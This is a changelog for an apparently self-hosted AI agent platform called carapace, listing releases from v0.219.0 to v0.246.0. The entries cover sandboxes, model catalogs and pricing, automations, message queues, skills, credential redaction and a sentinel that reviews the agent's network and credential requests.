# CHANGELOG

## v0.246.0 (2027-01-01)

### ✨ Introduce new features

- feat: Tell the agent about its sandbox's memory and CPU limits

### 🐛 Fix a bug

- fix: Leave caches out of the agent's memory note

## v0.245.5 (2026-12-28)

### ⬆️ Upgrade dependencies

- chore: upgrade diff to 10.0.1
- chore: upgrade @fontsource/noto-emoji to 6.0.0

## v0.245.4 (2026-12-28)

### 🐛 Fix a bug

- fix: Clear pushes after a restart and on phones that slept

### 📝 Add or update documentation

- docs: Say that FCM's collapse key limit may not cover web push topics

## v0.245.3 (2026-12-26)

### 🐛 Fix a bug

- fix: Treat a lost exec connection like one that broke off

### 🔒️ Fix security or privacy issues

- fix: Keep the session token out of the pod spec and the exec URL

## v0.245.2 (2026-12-23)

### 🐛 Fix a bug

- fix: Drop a client that stops reading instead of blocking the turn
- fix: Catch the check's errors when httpx-ws wraps them
- fix: Recognize a dead sandbox container whatever the check meets
- fix: Say that the sandbox died when a command takes it down

## v0.245.1 (2026-12-23)

`CARAPACE_TOKEN` is now called `CARAPACE_BOOTSTRAP_ADMIN_PASSWORD`. Before you update, add the new name with the same value to your Secret or `.env`: with only the old name set, the server doesn't start. Both can be set at the same time, so you can remove the old one after the update. Docker Compose also needs the new `docker-compose.yml`, which passes the variable on.

### 🐛 Fix a bug

- fix: Show a handed-over message after the text it followed
- fix: Don't run automations whose owner is disabled or deleted
- fix: Keep refusing a knowledge directory the database doesn't know
- fix: Start with a new admin account after `admin` was deleted

### ♻️ Refactor code

- refactor: Rename CARAPACE_TOKEN to CARAPACE_BOOTSTRAP_ADMIN_PASSWORD
- refactor: Take a queued run's owner from the active session

### 💡 Add or update comments in source code

- docs: Say that a model request saves the agent's text too

### 📝 Add or update documentation

- docs: Describe the switch from CARAPACE_TOKEN in the changelog

## v0.245.0 (2026-12-23)

### ✨ Introduce new features

- feat: Let "Default" in a session mean the user's own default model

### 🐛 Fix a bug

- fix: Report a sentinel default that can't be built on the next turn

### ♻️ Refactor code

- refactor: Build the sentinel's agent when it is needed

## v0.244.0 (2026-12-22)

### ✨ Introduce new features

- feat: Give the model picker and the default models a new look

### 🐛 Fix a bug

- fix: Group models by the prefix of their connection

## v0.243.0 (2026-12-22)

### ✨ Introduce new features

- feat: Sort the models of a connection by price

## v0.242.0 (2026-12-22)

### ✨ Introduce new features

- feat: Calculate costs with the price that the provider reports

### 🔒️ Fix security or privacy issues

- fix: Leave model keys out of the variables in the log
- fix: Don't repeat secrets in the answer to an invalid request

### 🐛 Fix a bug

- fix: Keep the context window of a llama.cpp model that isn't loaded

### 💬 Add or update text and literals

- fix: Don't call the equivalent cost a list price

### ✅ Add, update, or pass tests

- test: Keep failing DOM assertions from using up all memory

## v0.241.1 (2026-12-22)

### 🔒️ Fix security or privacy issues

- fix: Keep secrets out of the log if the database rejects a write

## v0.241.0 (2026-12-22)

### ✨ Introduce new features

- feat: Disable a whole model connection
- feat: Show prices in the model picker, and link models by the user's defaults
- feat: List the connections in use first
- feat: Show what models cost
- feat(models): sync the models with their providers' catalogs
- feat(models): show the last sync and models that are gone
- feat(models): offer the ChatGPT catalog for its connection
- feat(models): read the ChatGPT catalog with the connected users' logins
- feat(models): pick models from the list of every provider that has one
- feat(models): read the catalogs of the other providers
- feat(models): pick the models of a LiteLLM connection from its list
- feat(models): models follow what their provider reports
- feat(models): model rows and a panel that saves one model
- feat(models): logos for connection types and model families
- feat(models): lock ChatGPT models until the user connects a subscription
- feat(models): dialog to pick models from a connection's catalog
- feat(models): read the model catalog of a LiteLLM proxy
- feat(admin): split platform settings into Models and Defaults

### 🐛 Fix a bug

- fix: Change the ChatGPT login of all sessions despite a disabled sentinel model
- fix: Leave the models of a disabled connection out of the default roles
- fix: Don't show models as free when LiteLLM knows no price
- fix: Keep stored keys on their server and make the catalog sync more robust
- fix(models): keep the ChatGPT notice for models that are gone
- fix: Prefer llama.cpp's real context window to the trained one
- fix: Leave a fresh database empty until an admin saves a catalog
- fix(models): keep the catalog sync going and never forget what is known
- fix(models): leave OpenAI's own API alone and say what older Claude models reject
- fix(models): offer no batch-only models, read vLLM's context window
- fix(models): send the thinking setting to models behind a proxy
- fix(models): keep keys out of errors and vision out of the prompt prefix
- fix(chat): clear the composer's speech support timer on unmount
- fix(models): protect stored model IDs and keep proxies off OpenAI's prefix
- fix: migration 0037 no longer builds an endless list of prefixes
- fix(models): keep the focus in the picker and send a locked ID as typed

### 💄 Add or update the UI and style files

- feat: Tidy the header of a model connection
- fix: Narrow the gap before the dollar sign in German prices
- fix: Set prices in the mono font, with the dollar sign on both amounts
- fix: Show the dollar sign once per price, and tighten the columns
- feat: Line up prices so that expensive models stand out
- fix: Note missing tools only on models that may chat
- fix: Show less in the add models dialog
- feat(models): say why a sync fails and what a missing model means
- style(models): one format for token counts, aligned labels
- style(models): logos in the add dialog, one header row on phones
- style(models): align the catalog header with its columns

### 🔒️ Fix security or privacy issues

- fix(models): keep every failure of a ChatGPT login to that user and out of the log
- fix(models): never repeat a key that the provider quotes
- fix(models): never send the OpenAI key from the environment to another host

### 💬 Add or update text and literals

- fix: Write out how many users have set up the ChatGPT connection
- fix(models): say how to get a ChatGPT model list
- feat(models): say that ChatGPT users sign in on their own

### ♻️ Refactor code

- refactor(models): drop an exception type that is already covered
- refactor(models): record separately whether thinking can be turned off

### 🌐 Internationalization and localization

- i18n(models): keep the hint clear of other new texts

### ⚡️ Improve performance

- perf(models): go on with the list that was read to check a connection

### 📝 Add or update documentation

- docs: Say where the window for the compaction threshold comes from
- docs: Say exactly when a fresh instance starts to sync
- docs(models): name the connection tables and the catalog modules
- docs(models): put a comment above the line it explains
- docs(models): where the ChatGPT model list comes from
- docs: model connections

### 🚧 Work in progress

- wip: group the Models page by connection
- wip: connections own the endpoint and the credential
- feat(models): lock ChatGPT models until the user connects a subscription

### ✅ Add, update, or pass tests

- test(models): only adding needs a server that is reachable
- test(models): context sizes with three digits
- test: models and keys follow their connection

### 🎉 Begin a project

- chore: start the model connections integration branch

## v0.240.7 (2026-12-22)

### 🐛 Fix a bug

- fix(database): keep tokens and model keys out of database errors
- fix(codex): keep failed ChatGPT token requests out of the log

## v0.240.6 (2026-12-22)

### 🐛 Fix a bug

- fix(memory): estimate waiting tasks without a price again
- fix(usage): price models by provider and model name, not by the model ID prefix

## v0.240.5 (2026-12-21)

### ⬆️ Upgrade dependencies

- chore: upgrade nixpkgs to nixos-26.11

## v0.240.4 (2026-12-21)

### ⬆️ Upgrade dependencies

- chore: Lock file maintenance
- chore: upgrade all routine dependency updates

### 📌 Pin dependencies to specific versions

- chore: lock presswerk v0.30.2

### ✅ Add, update, or pass tests

- test: the tool call phase test no longer races the throttle

## v0.240.3 (2026-12-21)

### 🐛 Fix a bug

- fix(sessions): stay on the open session when an archive or delete finishes

### ✅ Add, update, or pass tests

- test(sessions): render the app shell once per navigation test

## v0.240.2 (2026-12-21)

### 🐛 Fix a bug

- fix(server): API GETs send Cache-Control: no-store only

## v0.240.1 (2026-12-21)

### 📌 Pin dependencies to specific versions

- chore(skills): pin the seeded carapace-api skill to the commit without the scope refusal

### 🔥 Remove code or files

- fix(skills): carapace runs with whatever key the user gives it

## v0.240.0 (2026-12-20)

### ✨ Introduce new features

- feat(skills): bundled carapace skill, the agent drives its own instance over the REST API

### 📌 Pin dependencies to specific versions

- chore(skills): pin the seeded carapace-api skill to its reviewed commit
- chore(skills): list carapace-api in the seeded skills flake, off until set up

### 🔒️ Fix security or privacy issues

- fix(skills): carapace sends its key to the configured instance only

### 🚚 Move or rename resources (e.g.: files, paths, routes)

- refactor(skills): name the bundled skill carapace-api

## v0.239.9 (2026-12-20)

### ⬆️ Upgrade dependencies

- chore: upgrade actions/upload-pages-artifact action to v5.0.1
- chore: upgrade croniter to 8.0.0
- chore: upgrade mermaid to 13.0.0

## v0.239.8 (2026-12-15)

### 🚸 Improve user experience / usability

- ux: archive a chat from its own header button

## v0.239.7 (2026-12-14)

### ⬆️ Upgrade dependencies

- chore: upgrade Presswerk to v0.30.1 and migrate publisher credentials

### 🔧 Add or update configuration files

- chore: track the Presswerk input tag with Renovate

## v0.239.6 (2026-12-14)

### 🐛 Fix a bug

- fix: provision Git before publishing a login and isolate checkout cleanup
- fix: reserve deleted usernames so new accounts cannot inherit earlier data
- fix: resolve React Compiler rule violations in chat and memory views

### ⬆️ Upgrade dependencies

- chore: replace ESLint with Oxlint and upgrade TypeScript to 7

## v0.239.5 (2026-12-14)

### 🐛 Fix a bug

- fix: revoke login sessions on failed account creation
- fix: restore failed account fields without undoing concurrent edits
- fix: roll back only the account changed by a failed admin request
- fix: restrict CLI recovery messages to disabled file backends
- fix: carry safe credential failures through cgate and ccred
- fix: require explicit opt-in for file credentials in Compose

### 📝 Add or update documentation

- docs: distinguish the shared Compose vault from authenticated per-user proxies

### ✅ Add, update, or pass tests

- test: cover cgate stderr for backend and unrelated 503 responses

## v0.239.4 (2026-12-14)

### 🐛 Fix a bug

- fix: preserve code block styles when the first fence is Mermaid

### 📝 Add or update documentation

- docs: seed session controls and budgets in the documentation skill
- docs: separate session controls and budgets from the session reference
- docs: seed the expanded carapace-docs index in new knowledge repos
- docs: split the development guide and simplify sidebar labels
- docs: link demo screenshots to their full-size PNGs
- docs: keep the timeline and automation legends readable without images
- docs: show turn timing, live artifacts and run outcomes with demo data
- docs: distinguish live coverage from queued digest dependencies
- docs: diagram local compaction, digest coverage and push decisions
- docs: qualify follow-up when Git sends no status report
- docs: show when a push lands and a skill becomes usable
- docs: show proxy checks and what survives sandbox suspension
- docs: distinguish stalled queue order and reconnect-only cleanup
- docs: show how messages, approvals and reconnects reach a running turn
- docs: link the Bitwarden volume upgrade to Credentials
- docs: give credentials, API login and push setup one home each
- docs: put Kubernetes preflight checks before install and separate upgrades
- docs: warn about unpushed workspace changes beside /reload

## v0.239.3 (2026-12-14)

### 💄 Add or update the UI and style files

- style: keep reference table labels beside their values on phones

### 📝 Add or update documentation

- docs: keep test status out of the backup procedure
- docs: limit workspace exclusion and spell out rollback risks
- docs: pin the bundled index with backup and restore
- docs: cover cold backups of server files and bundled Postgres
- docs: distinguish lasting preferences, long-term memory and chat compaction
- docs: explain what a manual run does without a click path
- docs: walk through a manual run before scheduling an automation
- docs: distinguish offline skill tests from gated commands
- docs: lead with using, installing and writing skills
- docs: link first-run symptoms to the relevant checks and fixes
- docs: put the component map above the component descriptions
- docs: describe the detailed graph by its connections
- docs: lead Architecture with a request and move the module map to Development

## v0.239.2 (2026-12-13)

### 📌 Pin dependencies to specific versions

- chore(skills): seed the first-chat guide in the docs index

### 📝 Add or update documentation

- docs: pin the guide to the new concept page
- docs: explain privacy, approval scope and what outlives the tab
- docs: give account holders a first-chat guide
- Explain why an English Wikipedia search can request both domains
- Guide readers from installation to their first chat
- Restrict the data directory and clarify what the server persists
- Correct deployment examples, session behavior and API contracts

## v0.239.1 (2026-12-13)

### 📌 Pin dependencies to specific versions

- chore(skills): seed the updated docs index and frontmatter guidance

### 🔥 Remove code or files

- Remove unused v0.199.0 skill migration fixtures

### 📝 Add or update documentation

- docs: retire the skill flakes migration guide and script

## v0.239.0 (2026-12-13)

### ✨ Introduce new features

- feat: add the carapace-docs skill
- feat: publish the existing Markdown docs as a searchable Starlight site

### 🐛 Fix a bug

- fix: validate repository links before mapping them to docs routes

### 📌 Pin dependencies to specific versions

- chore(skills): seed carapace-docs in new knowledge repos

## v0.238.2 (2026-12-13)

### 💄 Add or update the UI and style files

- fix: align tool call rows on the first text baseline

## v0.238.1 (2026-12-13)

### 🐛 Fix a bug

- fix: let the first warm pool fill reach the proxy

### 🔒️ Fix security or privacy issues

- fix: check egress before each sandbox starts

## v0.238.0 (2026-12-13)

### ✨ Introduce new features

- feat: sweep color across active tool text

### 🐛 Fix a bug

- fix: keep mobile tool activity visible with reduced motion
- fix: keep running tool badges aligned

### 💄 Add or update the UI and style files

- style: center the chat waiting indicator

## v0.237.0 (2026-12-13)

### ✨ Introduce new features

- feat: Create a persistent session when saving an automation

### 🐛 Fix a bug

- fix: Remove stale skill settings and credentials on save

### 📝 Add or update documentation

- docs: Describe switching unattended mode in place

## v0.236.0 (2026-12-12)

### ✨ Introduce new features

- feat: more tortoise phrases and poses, rolled per request and step

### 💄 Add or update the UI and style files

- style: keep the tortoise's dark props visible in dark mode

## v0.235.5 (2026-12-12)

### 🔧 Add or update configuration files

- chore: let LOGURU_DIAGNOSE and LOGURU_BACKTRACE turn off variable values in tracebacks

### 📝 Add or update documentation

- docs: name LOGURU_BACKTRACE as an extraEnv entry
- docs: quote LOGURU_DIAGNOSE's value in extraEnv

## v0.235.4 (2026-12-12)

### 🐛 Fix a bug

- fix: put a failed server commit's paths back to HEAD
- fix: share one lock per knowledge repo between server commits and landing pushes
- fix: close only turns the session state names as running
- fix: settle reviews a restart cut off, document cut-off turns
- fix: end a turn that a server restart cut off
- fix: a schema's own type decides its flag, allOf is only unwrapped
- fix: the mcp bridge takes an optional scalar or a named enum as a plain flag
- fix: record the sentinel's usage request by request
- fix: record usage per model response and save it at once

### 🔒️ Fix security or privacy issues

- fix: redact credentials by their format, test the remaining hook checks
- fix: keep WebSocket credentials out of the log and let tickets expire after a minute

## v0.235.3 (2026-12-12)

### 🐛 Fix a bug

- fix: a request without a running exec is refused before any policy check
- fix: a domain review the session's budget refuses is recorded as a denial

### 🔥 Remove code or files

- refactor: remove the per-exec set of notified domains

## v0.235.2 (2026-12-12)

### 🐛 Fix a bug

- fix: start a push's clock once it has its turn, survive a failed cleanup
- fix: cap pushes in progress, close requests of archived sessions, report late landings
- fix: stop the clock and free the push lock while a push is reviewed
- fix: review rows keep their parent, policy rows keep theirs, a refused push review ends its row
- fix: a boundary review's outcome finishes its own row, also after its exec ended

### ✅ Add, update, or pass tests

- test: give the image smoke's push a push id
- test: give the artifact push test a push id

## v0.235.1 (2026-12-12)

### 🔒️ Fix security or privacy issues

- fix: bound git's allocations and the rendered flake.lock changes of a push

### 📝 Add or update documentation

- docs: name the ordinary pushes that hit the memory limits

## v0.235.0 (2026-12-12)

### ✨ Introduce new features

- feat: bound the memory of a sandbox push

### 🐛 Fix a bug

- fix: a review the budget refuses is recorded, policy denials dedupe by path set
- fix: every credential review is recorded, also the second one of an exec
- fix: limit the push options to pushes, count only processed pushes as accepted

### ♻️ Refactor code

- refactor: share the path list between directories, keep limits to the push

## v0.234.3 (2026-12-12)

### 🐛 Fix a bug

- fix: a failed handshake ends the subscription, a reconnect drops the open bubbles
- fix: a client that connects mid-stream gets what the model request wrote so far

### ✅ Add, update, or pass tests

- test: two tests no longer race the runner

## v0.234.2 (2026-12-12)

### 🔒️ Fix security or privacy issues

- fix: case-fold reserved ref names instead of lowercasing them
- fix: compare reserved ref names without case

## v0.234.1 (2026-12-12)

### 🔒️ Fix security or privacy issues

- fix: refuse a tag named like the default branch
- fix: refuse pushed branches and tags that shadow Git's own names
- fix: sync the knowledge repo by full ref names
- fix: accept only branches and tags from sandboxes and ignore replace refs

## v0.234.0 (2026-12-12)

### ✨ Introduce new features

- feat(sentinel): the exec report tells the agent not to retry a denied domain unchanged
- feat(sentinel): say who reads a denial and keep the batch rule in the fixed instructions
- feat(sentinel): deny an unclear proxy domain with a question before escalating

### 🐛 Fix a bug

- fix: review a new branch from its fork point, not from the empty tree

### ✅ Add, update, or pass tests

- test: cover the flake.lock base of a new branch, document empty reviews

## v0.233.5 (2026-12-12)

### ⬆️ Upgrade dependencies

- chore: Lock file maintenance

### 🔒️ Fix security or privacy issues

- feat: send a full Content-Security-Policy from the web UI

### 📝 Add or update documentation

- docs: explain that other sites can no longer embed the web UI

### ✅ Add, update, or pass tests

- test: ignore response timing in the streamed request shape test

## v0.233.4 (2026-12-12)

### 🐛 Fix a bug

- fix: a granted credential does not wait behind another request's review
- fix: review parallel credential and up-front requests of an exec one at a time

## v0.233.3 (2026-12-10)

### 🐛 Fix a bug

- fix: report an exec that raised, settle after a failed recreate, name credentials
- fix: settle an exec's boundary requests when it ends and tell the agent

## v0.233.2 (2026-12-08)

### 🐛 Fix a bug

- fix(chat): a running read of an image path shows as viewing it, whatever its range
- fix(chat): a read of an image says it viewed the image, not lines of it

### ✅ Add, update, or pass tests

- test: wait for the queued turn instead of sleeping in two queue tests

## v0.233.1 (2026-12-08)

### 🐛 Fix a bug

- fix: keep a vault item's metadata readable and redact in one pass
- fix(compaction): a request just over the provider's threshold is no skipped compaction

### 🔒️ Fix security or privacy issues

- security: redact vended credential values from tool results

### ♻️ Refactor code

- refactor(config): one context window fallback, and the Skipped bullet rewrapped

## v0.233.0 (2026-12-07)

### ✨ Introduce new features

- feat: the "Back to chats" dot also shows a session that needs you

## v0.232.0 (2026-12-07)

### ✨ Introduce new features

- feat: a dot on "Back to chats" when the session list marks a failure or an unread session

## v0.231.0 (2026-12-07)

### ✨ Introduce new features

- feat: an Access block on the automation page for skills, credentials and knowledge pushes
- feat(automations): a per-automation toggle for pushing to the knowledge repo
- feat(automations): limit the skills and credentials of the sessions an automation creates

### 🐛 Fix a bug

- fix(automations): review of the access limits

### 📝 Add or update documentation

- docs(credentials): the credential limit's caveat when an automation may push
- docs(automations): access limits for skills and credentials

### 🎨 Improve structure / format of the code

- style: Automation keeps its doc comment, ReactNode imported as a type

### 🚧 Work in progress

- chore: start integration branch for automation allowlists (#873)

### 🔥 Remove code or files

- remove(automations): drop the skills/config.json push guard

## v0.230.1 (2026-12-07)

### 🐛 Fix a bug

- fix: let the session-mode toggle's labels wrap instead of overflowing the Session group

## v0.230.0 (2026-12-07)

### ✨ Introduce new features

- feat: show the app's sections in the Knowledge browser's sidebar too
- feat: show the app's sections in the sidebar on pages that are not chats

### 🐛 Fix a bug

- fix: keep the sandbox usage banner on pages that show the app's sections

## v0.229.0 (2026-12-07)

### ✨ Introduce new features

- feat(automations): runs carry their session's title

### 🐛 Fix a bug

- fix(automations): review of the redesigned page

### 💄 Add or update the UI and style files

- ui(automations): the automation page as When, Do, Where with a runs rail

### 🌱 Add or update seed files

- chore(demo): mail triage runs with titles of their own and a markdown prompt

## v0.228.0 (2026-12-07)

### ✨ Introduce new features

- feat: show how long a run waited in the queue, and link its turn's timeline
- feat: let a browser draw the sidebar's session emoji monochrome
- feat: show an automation's icon in its badges and on its runs' trigger lines
- feat: let run now record a manual run
- feat: record automation runs and serve their history with costs
- feat: show automations as cards, with a page per automation and its run history

### 🐛 Fix a bug

- fix: drop only an hour's padding from the cron text, and give the quiet switch the off track
- fix: instant controls show what the server has, and Save sends only the draft's fields
- fix: let a card's last run truncate on a phone instead of overflowing
- fix: page runs by a self-contained cursor and start backfilled runs at their own event

### 💄 Add or update the UI and style files

- style: keep the card switch's track neutral when on, the accent only on its knob
- style: a quiet card switch, times on the locale's clock, the automation's icon on a queued run

### 📝 Add or update documentation

- docs: list the automation run history in the architecture's module map
- docs: say what the automation page's Save sends
- docs: describe the automation cards and page, and drop the old page's strings

### ✅ Add, update, or pass tests

- test: cover the automation page's saving, its history and the overview
- test: cover the automation helpers and the card in every run state

### 🚧 Work in progress

- chore: start the automation runs integration branch

### 🌱 Add or update seed files

- chore: seed automations in every state with their runs and costs

## v0.227.3 (2026-12-06)

### 💄 Add or update the UI and style files

- style: share the trigger header's divider with the move line, and keep the move row's reason on one line
- style: let a long reason give way first on the move line, and word a move only once its direction is known
- style: keep the move line as a one-line divider, and name send_file's file plainly
- style: show a move_session call as a worded row, and no move line in the transcript

### 🍱 Add or update assets

- chore: let the demo's forwarded mail run send the invoice with send_file

### 📝 Add or update documentation

- docs: put TriggerHeader's docstring back above it
- docs: scope the prefix-caching rule to a session's lifetime

## v0.227.2 (2026-12-06)

### 🐛 Fix a bug

- fix: split off only an emoji shown as one, never a title's whole text

### 💄 Add or update the UI and style files

- style: stand a session title's leading emoji in its own column in the sidebar

### ✅ Add, update, or pass tests

- test: drop names the emoji column test copied from its neighbour

## v0.227.1 (2026-12-06)

### 🐛 Fix a bug

- fix: no move for an archived session in the header menu, an open eye when nothing is hidden
- fix: show a sidebar row's open menu, whose own root carries data-open
- fix: let the background footer count what is hidden, not every background session

### 🚸 Improve user experience / usability

- ux: list an automation's only session among the chats instead of in a group
- ux: open the automation from its badge in the sidebar
- ux: move a session to the background from its menus, with layer icons

### 📝 Add or update documentation

- docs: describe the sidebar's move menu entries, footer counts and lone automation sessions

## v0.227.0 (2026-12-06)

### ✨ Introduce new features

- feat: queued runs show their automation in the queue list
- feat: automation runs wait in the session's queue
- feat: a send-now button on every queued message
- feat: show the server's message queue above the composer
- feat: send a queued message to the running turn now
- feat: server-side message queue
- feat: group the user messages of one turn in the chat
- feat: turns with several user messages
- feat: one push per call for attention, carapace's cause worded by the client
- feat: push when the agent brings a session forward, keep background turns quiet
- feat: the agent and carapace move sessions too
- feat: group the sidebar by automation and hide background sessions behind hints
- feat: sessions live in the foreground or the background
- feat: mark a session whose latest turn failed until it is read
- feat: show a trigger header for turns an automation started
- feat: automations own their sessions
- feat: lay out the sidebar's automation groups and background hints
- feat(ui): the chat acts over REST, the WebSocket only sends
- feat(api): drive sessions over REST: send, cancel, approve, retry, reset, title, compaction

### 🐛 Fix a bug

- fix: count a turn the agent ends with task_failed as failed
- fix: user actions, not message kinds, restart a queue and clear pushes
- fix: the queue's integration review findings
- fix: hand over atomically, after retry feedback too, and drop stale marks
- fix: a send that fails keeps its text and the running turn
- fix: only the user's Stop hands a cancelled turn over to the queue
- fix: stack a turn's messages before any other hook sees its first request
- fix: load an automation's next runs once, and never into a newer list
- fix: load an automation's runs and assignable chats from the server
- fix: ask for attention only when a push went out, and clear the approval push
- fix: keep the agent's call for the user, and carapace's reason translatable
- fix: keep revealed pages consistent across re-reveals and reconnects
- fix: start a fork in the foreground, and store every state's visibility
- fix: keep a run's archiving out of the owner's way, and owners within one user
- fix: show a session in both the foreground list and a reveal page once
- fix: keep an automation's group when its only foreground session is pinned
- fix(migration): renumber drop_slash_events to 0026, after the released 0025
- fix(matrix): suggest the joined room a mistyped room ID is close to
- fix(migration): remap the current extraction's facts too, drop dead command renderings
- fix: compaction claims the session; best-effort retitle; stale answers are no error
- fix(api): typed OpenAPI schema for model entries; catalog removal keeps its siblings
- fix(api): session actions use the shared owned-session check after the merge of #814
- fix(api): compaction refuses archived sessions, sends claim the turn before awaiting

### ♻️ Refactor code

- refactor: one trigger kind alias, reused labels, a real demo automation
- refactor: lay out background hints from server summaries and loaded pages
- refactor: rename jobs to automations
- refactor: home composer keeps a failed start's text via onSend's promise
- refactor(api): remove a catalog by ?ref= instead of a path segment
- refactor(api): REST names for catalog removal and skill updates, typed /models
- refactor(server): move the sandbox, internal, meta and git APIs into their own modules

### 💄 Add or update the UI and style files

- style: keep the header's owner badge off phones, where the title needs the room
- ui: send on an archived session unarchives it

### 🗃️ Perform database related changes

- feat(db): delete persisted slash command events and renumber what follows

### 🔒️ Fix security or privacy issues

- fix(auth): make sessions:approve a right of its own, keep read-only sockets out of presence

### 💬 Add or update text and literals

- chore: word the foreground push setting for both the agent and approvals

### ⚡️ Improve performance

- perf: find a session's latest root span without reading its child spans

### 📝 Add or update documentation

- docs: say which failed turns stall the queue and unmark send now
- docs: send now, run badges, run outcome and turn ownership across the docs
- docs: send now after retry feedback, and marks without a running turn
- docs: queued runs; keep the run context off the wire
- docs: the queue list and recall in the web UI
- docs: the message queue's REST and WebSocket side
- docs: settle the review threads on the automations integration PR
- docs: describe the sidebar's groups, hints and reveal
- docs: say what the composer notice is, not where it goes

### ✅ Add, update, or pass tests

- test: wait for a turn's end, done callback included, and drain without spinning
- test: queued runs answered after deletion; run context on every start
- test: a scheduled run at a busy session waits
- test: queue list and recall dialog in the composer
- test: the compaction rail counts folded turns

### 🚧 Work in progress

- wip: integration review fixes
- wip: message queue wire contract and frontend
- wip: server-side message queue
- chore: start the API restructuring integration branch (#811)

### 🌱 Add or update seed files

- chore: seed a run its agent brought forward with a reason
- chore: seed two failed sessions to show the failure marker
- chore: seed a demo session with an automation run

### 🔥 Remove code or files

- refactor(session): remove server-side slash commands
- test: drop the tab list change detector

### 🎉 Begin a project

- chore: start integration branch for the message queue (#836)
- chore: start integration branch for automations and session visibility (#827)

### 🚚 Move or rename resources (e.g.: files, paths, routes)

- ui: move jobs and admin out of settings into their own pages

## v0.226.1 (2026-12-05)

### 🐛 Fix a bug

- fix(admin): sort the age column by age, and show focus on sort headers

### 💄 Add or update the UI and style files

- ui(admin): sort the sandbox table by any column

## v0.226.0 (2026-12-05)

### ✨ Introduce new features

- feat(admin): show sandbox disk usage in the sandbox list

### ♻️ Refactor code

- refactor(admin): render the disk cell through one wrapper

## v0.225.0 (2026-12-05)

### ✨ Introduce new features

- feat(sentinel): give the sentinel what read_skill returned

### ♻️ Refactor code

- refactor(sentinel): persist the due skill-read re-injection, quote read lines

### 📝 Add or update documentation

- docs(skills): where a skill puts rules for the sentinel and what it sees

## v0.224.2 (2026-12-05)

### 🐛 Fix a bug

- fix(archive): write session archives as schema_version 2

### 📝 Add or update documentation

- docs(archive): point the schema version comment at the format docs
- docs(agents): breaking archive changes bump the schema_version
- docs(readme): an overview of the bundled skills, some batteries included

## v0.224.1 (2026-12-05)

### 🚸 Improve user experience / usability

- feat(credentials): the slot picker offers only logins and warns on other types

## v0.224.0 (2026-12-05)

### ✨ Introduce new features

- feat(skills): matrix shows and sends emoji reactions

### 📌 Pin dependencies to specific versions

- chore(skills): seed matrix at the commit with the reaction fixes
- chore(skills): seed matrix at the commit with reactions

### 🐛 Fix a bug

- fix(skills): matrix reactions and malformed events cannot fake or break output

## v0.223.1 (2026-12-05)

### 🐛 Fix a bug

- fix(credentials): the slot picker ranks logins first for OAuth slots too

### 📝 Add or update documentation

- docs: an OAuth vault entry is a login with the state as its password

## v0.223.0 (2026-12-05)

### ✨ Introduce new features

- feat(skills): bundled matrix skill, reading and sending as the user's account

### 📌 Pin dependencies to specific versions

- chore(skills): seed matrix at the commit with the m.bridge fix
- chore(skills): seed matrix at the commit with the review fixes
- chore(skills): list matrix in the seeded skills flake, off until set up

### 🐛 Fix a bug

- fix(skills): a malformed m.bridge event no longer breaks matrix-rx
- fix(skills): matrix output that other people's names and edits cannot fake

## v0.222.3 (2026-12-05)

### 🐛 Fix a bug

- fix(skills): read the forges' file, tag and commit views in URLs
- fix(skills): a repository URL names its root flake, a path after it the folder

## v0.222.2 (2026-12-04)

### 🐛 Fix a bug

- fix(database): migrate SQLite with foreign keys off so table rebuilds don't cascade
- fix(database): hint at the Matrix token file only where Matrix was set up

### ♻️ Refactor code

- refactor(sessions): record a session's origin instead of a channel
- refactor: collapse what the Matrix and CLI removal left single-purpose

### ➕ Add a dependency

- build: declare pydantic in the base dependencies

### 🔥 Remove code or files

- feat(cli): remove the CLI client and the carapace skill
- feat(channels): remove the Matrix channel
- chore: start removing the Matrix channel and the CLI client

### 💡 Add or update comments in source code

- docs(database): name the connection the app hands Alembic

### 🔊 Add or update logs

- feat(database): name the files the Matrix migration leaves behind

## v0.222.1 (2026-12-04)

### 🐛 Fix a bug

- fix(home): keep the tortoise's head on its neck in the reading and coffee poses

## v0.222.0 (2026-12-04)

### ✨ Introduce new features

- feat(sidebar): one status icon per session row
- feat(sessions): live status for the session list

### 🐛 Fix a bug

- fix(sessions): reload the live session list on every socket open

### ✅ Add, update, or pass tests

- test(sessions): await the turn and escalation tasks instead of polling

## v0.221.0 (2026-12-04)

### ✨ Introduce new features

- feat(sidebar): move knowledge sync into the account menu

### 🐛 Fix a bug

- fix(skills): refuse a skill update while an update check runs
- fix(skills): keep an applied update current while its skill rebuilds

### 💄 Add or update the UI and style files

- style(sidebar): drop channel label and saved icon from session rows

### ♻️ Refactor code

- refactor(sidebar): give the Knowledge entry's sync status its own component

### ✅ Add, update, or pass tests

- test(skills): give the update test's repo a committer identity

## v0.220.0 (2026-12-03)

### ✨ Introduce new features

- feat(home): minimal home page with a tortoise instead of open loops

### ♻️ Refactor code

- refactor(ui): share the logo's tortoise geometry between both tortoises

## v0.219.9 (2026-12-03)

### 🐛 Fix a bug

- fix: trust knowledge repos per git call, not in the global config

## v0.219.8 (2026-12-03)

### ⬆️ Upgrade dependencies

- chore: upgrade cachix/cachix-action action to v18.0.0

## v0.219.7 (2026-12-03)

### 🐛 Fix a bug

- fix: open attended job notifications at the final answer

## v0.219.6 (2026-12-03)

### 🐛 Fix a bug

- fix: cut read_skill's appended part, never its SKILL.md
- fix: read_skill returns the whole SKILL.md

### ✅ Add, update, or pass tests

- test: the file list stays within read_skill's own output budget

## v0.219.5 (2026-12-03)

### ⚡️ Improve performance

- perf: keep the hot-sandbox prefetch out of live sessions' way
- perf(credentials): keep vault reads in memory for 120 seconds

### 🐛 Fix a bug

- fix(credentials): keep no read that raced a vault write

### 🔧 Add or update configuration files

- feat(credentials): make the credential cache TTL configurable

## v0.219.4 (2026-12-03)

### ⚡️ Improve performance

- perf: keep check hashes stable across release commits
- perf: run the pytest check in parallel with pytest-xdist

### 🐛 Fix a bug

- fix: find version contexts without a regex over the lock files

### 👷 Add or update CI build system

- ci: let same-repository PRs push to Cachix

### ✅ Add, update, or pass tests

- test: make three order- and timing-dependent tests deterministic

## v0.219.3 (2026-12-02)

### ⚡️ Improve performance

- perf: read skills/ at HEAD from Git once per commit

## v0.219.2 (2026-12-02)

### 🐛 Fix a bug

- fix: resume with the current command and restore a lost skill profile
- fix: keep no sandbox setup in the container layer

### 💬 Add or update text and literals

- feat: stale image hint on scaled-down sandboxes says resume switches the image

## v0.219.1 (2026-12-02)

### ⚡️ Improve performance

- perf: one sandbox listing per session start, read raw

## v0.219.0 (2026-12-02)

### ✨ Introduce new features

- feat: ferret's description without the sources placeholder, overrides append to it

### 💬 Add or update text and literals

- feat: ferret's description says what it covers; how eagerly to use it is the repo's override

